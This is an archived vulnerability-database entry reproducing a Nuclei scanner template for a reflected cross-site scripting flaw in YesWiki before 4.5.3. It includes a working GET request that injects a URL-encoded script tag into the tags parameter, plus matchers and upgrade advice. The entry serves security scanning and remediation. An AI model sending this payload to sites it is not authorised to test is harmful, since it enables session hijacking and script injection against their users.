---
title: 'yeswiki-reflected-xss: YesWiki - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: yeswiki
product: YesWiki
published: '2026-06-17'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yeswiki/yeswiki-reflected-xss.yaml
biupoc_url: https://poc.biu.life/ti/WK5iAAIJcUmfNJ-AMA394pYPCpf5lG5uYxK24CPl3GrPOJH2bSbc_nwPo6kmftp-m6Bq5-2Asn9musfnxiHJ6ozOa7gJ1u0OthxOxw
references: []
---

# yeswiki-reflected-xss: YesWiki - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WK5iAAIJcUmfNJ-AMA394pYPCpf5lG5uYxK24CPl3GrPOJH2bSbc_nwPo6kmftp-m6Bq5-2Asn9musfnxiHJ6ozOa7gJ1u0OthxOxw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：YesWiki
- **收录日期**：2026-06-17
- **PoC 状态**：Public

## 描述

YesWiki versions < 4.5.3 are vulnerable to multiple reflected cross-site scripting (XSS) vulnerabilities, allowing arbitrary JavaScript execution.

## PoC

```yaml
id: yeswiki-reflected-xss

info:
  name: YesWiki - Cross-Site Scripting
  author: MuhammadWaseem
  severity: high
  description: |
    YesWiki versions < 4.5.3 are vulnerable to multiple reflected cross-site scripting (XSS) vulnerabilities, allowing arbitrary JavaScript execution.
  impact:
    Attackers can steal cookies, hijack user sessions, deface websites, or embed malicious content.
  remediation: |
    Upgrade to YesWiki version 4.6.0 or later.
  reference:
    - https://github.com/YesWiki/yeswiki/security/advisories/GHSA-5724-x3rh-5qqq
  metadata:
    verified: true
    max-request: 1
    shodan-query: "yeswiki"
  tags: xss,yeswiki,cms

http:
  - method: GET
    path:
      - "{{BaseURL}}/?PagePrincipale/listpages&tags=%22%3E%3Cscript%3Ealert(document.domain)%3C/script%3E"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<script>alert(document.domain)</script>"
          - "yeswiki-base"
        condition: and

      - type: word
        part: content_type
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 490a00463044022060e538d958aa6840280534c41004e6da815629ca5453ce8a4389398deace85e6022008d2c2b29589448241b09cc75842117e15098d4449a1a26189f89b4f31047842:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_yeswiki-reflected-xss-yeswiki-cross-site-scripting.yaml`](../../pocs/2026/2026_yeswiki-reflected-xss-yeswiki-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yeswiki/yeswiki-reflected-xss.yaml
- 无
